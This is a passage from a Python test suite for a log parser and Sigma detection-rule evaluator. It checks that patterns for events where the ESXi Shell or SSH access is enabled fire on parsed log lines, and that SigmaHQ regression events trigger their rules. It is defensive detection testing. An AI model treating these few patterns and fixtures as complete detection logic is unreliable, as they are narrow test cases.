        return bool(S.evaluate(X.sigma_event(X._flat(raw)), [r], {}))

    def test_message_after_key_value_pairs(self):
        self.assertTrue(self.fires(X.read("\n".join([self.HOSTD] * 3))[1][0], "*ESXi Shell*has been enabled*"))

    def test_line_split_into_unnamed_columns(self):
        fm, rows, _ = X.read("\n".join([self.VOBD] * 3))
        self.assertEqual("space", fm)
        self.assertTrue(self.fires(rows[0], "*SSH access has been enabled"))

    def test_plain_key_value_keeps_no_line(self):
        self.assertNotIn("_line", X.read("\n".join(["date=2025-01-01 srcip=1.2.3.4 dstip=5.6.7.8 action=deny"] * 3))[1][0])


@unittest.skipUnless(os.path.isdir("/opt/sigma-rules/regression_data"), "SigmaHQ rules not installed here")
class SigmaHQRegression(unittest.TestCase):
    def test_every_regression_event_fires_its_rule(self):
        loaded = S.load(dirs=("/opt/sigma-rules/rules", "/opt/sigma-rules/rules-emerging-threats",
                              "/opt/sigma-rules/rules-threat-hunting"), min_level="informational")
        byid = {r["id"]: r for r in loaded["rules"]}
        n, missed = 0, []
        for info in glob.glob("/opt/sigma-rules/regression_data/**/info.yml", recursive=True):
            with open(info) as f:
                meta = yaml.safe_load(f)
            rid = meta["rule_metadata"][0]["id"]
            for js in glob.glob(os.path.join(os.path.dirname(info), "*.json")):
                with open(js) as f:
                    text = f.read()
                evs, pos, dec = [], 0, json.JSONDecoder()
                while pos < len(text):                 # one object, a list, or several in a row
                    while pos < len(text) and text[pos].isspace():
                        pos += 1
                    if pos >= len(text):
                        break
                    obj, pos = dec.raw_decode(text, pos)
                    evs.extend(obj if isinstance(obj, list) else [obj])
                n += 1
                if rid not in byid or not any(S.evaluate(X._flat(e), [byid[rid]]) for e in evs):
                    missed.append(meta["rule_metadata"][0]["title"])
        self.assertGreater(n, 100)
        self.assertEqual([], missed)


if __name__ == "__main__":
    unittest.main()
